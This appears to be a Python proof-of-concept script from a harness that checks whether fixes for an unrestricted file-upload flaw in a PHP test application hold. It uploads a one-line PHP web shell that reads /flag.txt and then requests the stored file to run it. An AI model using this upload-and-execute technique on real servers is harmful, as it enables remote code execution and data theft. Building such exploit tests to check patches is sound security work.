"""Variant (class: unrestricted upload / RCE, CWE-434/94) - stored under the web root, run via GET.

Same upload entry point, but the flag is read by a second request rather than the inline include.
The uploaded ``.php`` file is stored at ``uploads/shell.php`` *under the document root*, so a plain
``GET /uploads/shell.php`` executes it through the PHP server and returns the flag. This still works
against a bad fix that only deletes the inline ``include`` while leaving the file stored under the
web root - which is exactly the degenerate control here. The reference fix stores uploads outside
the document root under a generated name and accepts only inert extensions, so the stored file is
neither predictable nor served.

Contract: as ``poc_target.py`` (argv[1] = edge URL; ARES_RUN_FLAG = fresh flag; verdict is the
last stdout line + exit code; the flag is never printed).
"""
import os
import sys
import urllib.error
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")

FILENAME = "shell.php"
CONTENT = "<?php echo file_get_contents('/flag.txt'); ?>"


def multipart(filename, content):
    boundary = "----ares-boundary-7a1d"
    body = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="file"; filename="{filename}"\r\n'
        "Content-Type: application/octet-stream\r\n\r\n"
        f"{content}\r\n"
        f"--{boundary}--\r\n"
    ).encode()
    return body, "multipart/form-data; boundary=" + boundary


def fetch(path, data=None, ctype=None):
    headers = {"Content-Type": ctype} if ctype else {}
    req = urllib.request.Request(base + path, data=data, headers=headers)
    return urllib.request.urlopen(req, timeout=25).read().decode("utf-8", "replace")  # noqa: S310


try:
    data, ctype = multipart(FILENAME, CONTENT)
    fetch("/upload.php", data, ctype)          # store the file under the web root
    body = fetch("/uploads/" + FILENAME)       # execute it with a second request
except urllib.error.HTTPError as exc:
    body = exc.read().decode("utf-8", "replace")
except Exception:  # noqa: BLE001
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
